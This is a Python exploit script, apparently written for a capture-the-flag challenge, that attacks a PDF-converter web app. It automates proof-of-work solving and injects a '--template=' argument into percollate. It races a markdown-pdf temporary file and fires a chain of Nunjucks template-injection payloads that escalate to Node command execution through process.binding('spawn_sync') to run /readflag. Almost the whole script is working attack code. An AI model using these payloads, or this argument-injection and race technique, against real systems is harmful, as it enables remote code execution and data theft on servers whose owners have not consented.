#!/usr/bin/env python3
"""Create a fresh instance and race mdpdf's _temp.html into percollate --template.

The source disclosed in attempt 02 shows:
- markdown-pdf writes /tmp/output/_temp.html, renders it with Chromium, then unlinks it.
- lite-pdf/percollate accepts injected --template=/tmp/output/_temp.html.

This script avoids the prior slow-image holder. It starts a markdown-pdf conversion
with attacker-controlled markdown, then hammers lite-pdf quickly while the known
temporary file exists. First payload proves Nunjucks evaluation with {{7*7}};
later payloads try Node command execution.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import queue
import re
import subprocess
import threading
import time
from pathlib import Path
from urllib.parse import quote, urljoin

import requests


BASE = os.environ.get("TARGET_BASE", "http://txg.chal2.teagod.tech:8988/").rstrip("/") + "/"
ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "race_hammer_mdpdf_template"
OUT.mkdir(exist_ok=True)


def save_response(label: str, resp: requests.Response) -> Path:
    prefix = OUT / re.sub(r"[^A-Za-z0-9_.-]+", "_", label).strip("_")
    prefix.with_suffix(".headers").write_text(
        f"URL: {resp.url}\nSTATUS: {resp.status_code}\n"
        + "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
        + "\n",
        errors="replace",
    )
    body = prefix.with_suffix(".body")
    body.write_bytes(resp.content)
    return body


def has_leading_zero_bits(digest: bytes, bits: int) -> bool:
    full = bits // 8
    if any(digest[i] for i in range(full)):
        return False
    rest = bits % 8
    return rest == 0 or (digest[full] >> (8 - rest)) == 0


def solve_pow(challenge: str, difficulty: int) -> tuple[int, float]:
    start = time.time()
    nonce = 0
    while True:
        digest = hashlib.sha256(f"{challenge}:{nonce}".encode()).digest()
        if has_leading_zero_bits(digest, difficulty):
            return nonce, time.time() - start
        nonce += 1


def extract_urls(text: str) -> list[str]:
    urls = set(re.findall(r"https?://[^\s\"'<>]+", text))
    for attr in ("href", "action", "src"):
        for match in re.finditer(attr + r"\s*=\s*[\"']([^\"']+)[\"']", text, re.I):
            urls.add(urljoin(BASE, match.group(1)))
    return sorted(u.rstrip(".,)];") for u in urls)


def create_instance() -> str:
    session = requests.Session()
    session.headers.update({"User-Agent": "ctf-race-hammer/1.0"})
    root = session.get(BASE, timeout=15)
    save_response("instancer_root", root)
    challenge_m = re.search(r"powChallenge\s*=\s*'([^']+)'", root.text)
    difficulty_m = re.search(r"powDifficultyBits\s*=\s*(\d+)", root.text)
    if not challenge_m or not difficulty_m:
        raise RuntimeError("could not parse instancer PoW")
    nonce, elapsed = solve_pow(challenge_m.group(1), int(difficulty_m.group(1)))
    created = session.post(
        urljoin(BASE, "/create"),
        data={"pow_nonce": str(nonce), "captcha": ""},
        timeout=30,
        allow_redirects=True,
    )
    save_response("instancer_create", created)
    urls = [u for u in extract_urls(created.text) if "google.com/recaptcha" not in u and ":8988" not in u]
    if not urls:
        raise RuntimeError("create did not return an app URL")
    app = urls[0].rstrip("/") + "/"
    (OUT / "instance.json").write_text(
        json.dumps({"app": app, "pow_nonce": nonce, "pow_elapsed": elapsed}, indent=2, sort_keys=True) + "\n"
    )
    for i in range(25):
        try:
            r = requests.get(app, timeout=5)
            save_response(f"app_ready_{i:02d}", r)
            if r.status_code == 200 and "PDF Converter" in r.text:
                return app
        except Exception as exc:
            (OUT / f"app_ready_{i:02d}.error").write_text(repr(exc) + "\n")
        time.sleep(2)
    raise RuntimeError(f"app never became ready: {app}")


def controlled_markdown_url(markdown: str) -> str:
    b64 = base64.b64encode(markdown.encode()).decode()
    return "https://httpbun.com/base64/" + quote(b64, safe="")


def pdf_text(path: Path) -> str:
    tools = [
        ["pdftotext", "-raw", str(path), "-"],
        ["mutool", "draw", "-F", "txt", "-o", "-", str(path)],
    ]
    for cmd in tools:
        try:
            proc = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=20)
            if proc.returncode == 0 and proc.stdout:
                return proc.stdout.decode("utf-8", errors="replace")
        except FileNotFoundError:
            continue
        except subprocess.TimeoutExpired:
            continue
    return path.read_bytes().decode("latin-1", errors="replace")


def start_mdpdf(app: str, marker: str, markdown: str, result_q: queue.Queue) -> threading.Thread:
    url = controlled_markdown_url(markdown)

    def worker() -> None:
        try:
            resp = requests.post(app + "convert", data={"converter": "markdown-pdf", "url": url}, timeout=70)
            save_response(f"{marker}_mdpdf", resp)
            result_q.put({"marker": marker, "status": resp.status_code, "bytes": len(resp.content)})
        except Exception as exc:
            result_q.put({"marker": marker, "error": repr(exc)})

    thread = threading.Thread(target=worker, daemon=True)
    thread.start()
    return thread


def render_once(app: str, marker: str, idx: int) -> dict:
    # Localhost is resolved from inside the challenge container by percollate.
    arg = "--template=/tmp/output/_temp.html http://127.0.0.1:3001/"
    try:
        resp = requests.post(app + "convert", data={"converter": "lite-pdf", "url": arg}, timeout=45)
    except Exception as exc:
        return {"idx": idx, "error": repr(exc)}
    body = save_response(f"{marker}_percollate_{idx:03d}", resp)
    if resp.status_code == 200 and resp.content.startswith(b"%PDF"):
        text = pdf_text(body)
    else:
        text = resp.text
    (OUT / f"{marker}_percollate_{idx:03d}.txt").write_text(text, errors="replace")
    flags = re.findall(r"NHNC\{[^}]+\}", text)
    interesting = bool(flags or "RACE_MARKER_49" in text or "RCE_PROBE_" in text or "uid=" in text)
    return {
        "idx": idx,
        "status": resp.status_code,
        "bytes": len(resp.content),
        "flags": flags,
        "interesting": interesting,
        "preview": text[:1200],
    }


def race_payload(app: str, marker: str, template_body: str, attempts: int = 18) -> dict:
    result_q: queue.Queue = queue.Queue()
    markdown = f"""# mdpdf race {marker}

<div>BEGIN_{marker}</div>
<div>{template_body}</div>
<div>END_{marker}</div>
"""
    holder = start_mdpdf(app, marker, markdown, result_q)
    rows = []
    # Chrome startup gives a short window after mdpdf writes _temp.html.
    time.sleep(0.15)
    for idx in range(attempts):
        row = render_once(app, marker, idx)
        rows.append(row)
        print(f"{marker} try {idx:02d}: status={row.get('status')} flags={row.get('flags')} interesting={row.get('interesting')}")
        if row.get("flags") or row.get("interesting"):
            break
        time.sleep(0.08)
    holder.join(timeout=5)
    holder_result = None
    try:
        holder_result = result_q.get_nowait()
    except queue.Empty:
        holder_result = {"marker": marker, "pending": True}
    return {"marker": marker, "holder": holder_result, "rows": rows}


def main() -> int:
    app = create_instance()
    print(f"app={app}")
    payloads = [
        ("arith", "RACE_MARKER_{{7*7}}"),
        ("title_ctor_version", "RCE_PROBE_{{ title.constructor.constructor('return process.version')() }}"),
        (
            "title_ctor_spawn",
            "RCE_PROBE_{{ title.constructor.constructor(\"return process.binding('spawn_sync').spawn({file:'/readflag',args:['/readflag','give','me','the','flag'],stdio:[{type:'pipe',readable:true,writable:false},{type:'pipe',readable:false,writable:true},{type:'pipe',readable:false,writable:true}]}).output[1].toString()\")() }}",
        ),
        (
            "items_ctor_spawn",
            "RCE_PROBE_{{ items.constructor.constructor(\"return process.binding('spawn_sync').spawn({file:'/readflag',args:['/readflag','give','me','the','flag'],stdio:[{type:'pipe',readable:true,writable:false},{type:'pipe',readable:false,writable:true},{type:'pipe',readable:false,writable:true}]}).output[1].toString()\")() }}",
        ),
    ]
    summary = []
    for marker, body in payloads:
        row = race_payload(app, marker, body)
        summary.append(row)
        if any(r.get("flags") for r in row["rows"]):
            break
        # If even arithmetic never evaluates, later SSTI payloads are unlikely to help.
        if marker == "arith" and not any(r.get("interesting") for r in row["rows"]):
            print("arithmetic marker not observed; continuing once with version payload anyway")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2, sort_keys=True) + "\n")
    flags = sorted({flag for row in summary for item in row["rows"] for flag in item.get("flags", [])})
    if flags:
        print("FLAGS:")
        for flag in flags:
            print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
